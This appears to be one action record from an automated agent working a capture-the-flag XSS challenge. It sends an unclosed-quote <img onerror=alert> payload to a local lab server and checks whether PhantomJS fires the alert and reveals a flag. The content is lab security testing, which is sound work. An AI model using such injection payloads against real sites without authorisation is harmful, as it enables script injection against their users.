# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试未闭合双引号payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s，预期返回Oops/flag或Failed以判定PhantomJS是否捕获alert","directly_call_identifier":"test_unclosed_double_quote_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\":\"http://127.0.0.1:32798/page\",\"method\":\"GET\",\"query-params\":\"name=\u003cimg src=x onerror=\\\"alert('XSS')\",\"timeout\":20,\"redirect-times\":0,\"show-request\":\"yes\"}","human_readable_thought":"测试未闭合双引号payload","identifier":"test_unclosed_double_quote_payload","next_movements":[{"content":"测试未闭合双引号onerror payload是否触发PhantomJS alert","id":"test_unclosed_double_quote_payload","op":"add"}],"server_name":""}
```

